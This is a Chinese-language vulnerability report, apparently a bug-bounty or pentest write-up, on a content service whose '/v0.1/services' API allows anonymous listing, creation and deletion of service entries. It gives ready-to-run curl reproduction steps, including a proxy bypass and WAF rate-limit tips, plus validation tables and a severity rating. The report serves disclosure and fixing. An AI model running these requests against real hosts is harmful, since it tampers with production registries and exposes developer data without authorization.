# 内容服务 cs `/v0.1/services` 控制面零认证读写

组件：SDP 内容服务 Content Service 1.91.2（`cs.<主域>`，Tomcat + Spring 风格 JSON API）
入口：`https://<CS_HOST>/v0.1/services`
结论：服务注册控制面三个动作（LIST / CREATE / DELETE）全部不校验身份；完全匿名、无需 Authorization/Cookie/SDP 头。

## 一、前置条件

- 能直连内容服务 443。**直连要求 `--noproxy '*'` / `trust_env=False`**，走企业/平台 CONNECT 代理常见挂起或 502，属假阴性。
- 不需要任何账号、令牌、Cookie、sdp-app-id。
- 请求间隔 ≥4s（前置 WAF 频率敏感，过快会 403/410 或被限速）。

## 二、复现步骤

### 1) 匿名读取全量服务清单（只读，先做）

```bash
curl -sS -k --noproxy '*' -D- \
  -H 'Accept: */*' \
  'https://<CS_HOST>/v0.1/services'
```

判据：`HTTP/1.1 200`、`Content-Type: application/json;charset=UTF-8`，body 为
`{"items":[{"service_id":"<uuid>","developer_uid":<uid>,"name":"<svc>","platform":"s3","env":8,"strategies":{...}}, ...]}`。

泄露字段：service_id、developer_uid（开发者主键 UID）、name、platform、env、strategies、存储 bucket 名。
典型体量：20 条服务 / 7.6KB。

### 2) 匿名创建服务（写验证，必须用自建唯一名）

```bash
curl -sS -k --noproxy '*' -D- -X POST \
  -H 'Content-Type: application/json' \
  -d '{"name":"zzqsvcz32163a","developer_uid":260114077674,"env":8,"platform":"s3","domain":"<CS_HOST>","host":"<CS_HOST>","info":"zzq probe","flag":1,"ploy_id":0,"expires":3600,"object_name_use_path":false}' \
  'https://<CS_HOST>/v0.1/services'
```

判据：`HTTP/1.1 201`，body 回 `{"service_id":"<新 uuid>","developer_uid":260114077674,"name":"zzqsvcz32163a","create_at":<ms>,"flag":1,"ploy_id":0,"expires":3600,...}`。

要点：`developer_uid` 由请求方任意指定，服务端不校验它与调用方身份/会话的任何绑定关系 —— 这是"零认证 + 客户端决定归属"的双重缺陷。

### 3) 匿名读回（证明真落库，排除回显假象）

```bash
curl -sS -k --noproxy '*' -D- 'https://<CS_HOST>/v0.1/services/serviceName/zzqsvcz32163a'
```

判据：200，返回的 `service_id` 与第 2 步一致。

### 4) 匿名删除（仅用于清理自建对象）

```bash
curl -sS -k --noproxy '*' -D- -X DELETE 'https://<CS_HOST>/v0.1/services/<第2步的 service_id>'
```

判据：`HTTP/1.1 200`、0 字节。

> 护栏：只删自己刚建的对象。对既有服务的 DELETE/PUT 破坏性可推断（同一 handler、同一套无校验代码路径），但不要实测。

## 三、参数绑定与校验次序（用于区分"业务校验"与"鉴权门"）

| 请求 body | 响应 |
|---|---|
| `{"developerUid":260114077674}`（驼峰字段名） | 400 `{"code":"CS/INVALID_ARGUMENT","message":"参数错误:developerUid"}` |
| `{"developer_uid":...,"name":"zzq-svc-32163"}`（名称含连字符） | 400 `参数错误:name`（服务名不允许 `-`） |
| `{"developer_uid":...,"name":"zzqsvcz32163a"}`（缺 env） | 400 `{"code":"CS/REQUIRE_ARGUMENT","message":"缺少参数:env"}` |
| 补 `env=8` | 201 创建成功 |

意义：错误全部是**参数级**错误码，从未出现 401/403/未登录 —— 证明该路由没有鉴权门，只是业务参数校验。

## 四、阴性/对照面（界定漏洞边界，避免夸大）

- `GET /v0.1/services/serviceName/<exist_svc>?sdk=js` / `?sdk=raw` / `?sdk=java` / 无 `sdk`：四种变体响应逐字节相同（约 713B），字段仅 service_id/developer_uid/domain/host/strategies/create_at/flag/ploy_id/platform/expires/object_name_use_path，**不含 accessKey/secretKey**。
- `GET /v0.1/hosts?serviceName=<exist_svc>`：200/约 919B，仅泄露 CDN 主机拓扑与 region。
- `GET /v0.1/services/{id}/keys`：404 Tomcat 原生页，无该 handler。

结论：本漏洞是**控制面未授权读写 + 服务清单泄露**，不是存储密钥泄露；不要据此宣称拿到 S3 读写凭据。

## 五、证伪条件（什么情况下这条不成立）

- 匿名 `POST /v0.1/services` 返回 401/403；
- 创建成功但 `GET /v0.1/services/serviceName/<名>` 返回 404（未落库）；
- `DELETE /v0.1/services/{id}` 返回非 200。

任一成立即判定该实例已收敛，停止在该资产投入。

## 六、影响与定级

- 完整性：匿名可在生产服务注册表创建条目（可污染清单、可抢占服务名、可伪造 developer_uid 归属）。
- 机密性：全量服务清单 + 开发者 UID + 平台/bucket 拓扑。
- 严重度 high（控制面写权限，但未直接取得数据面凭据）。
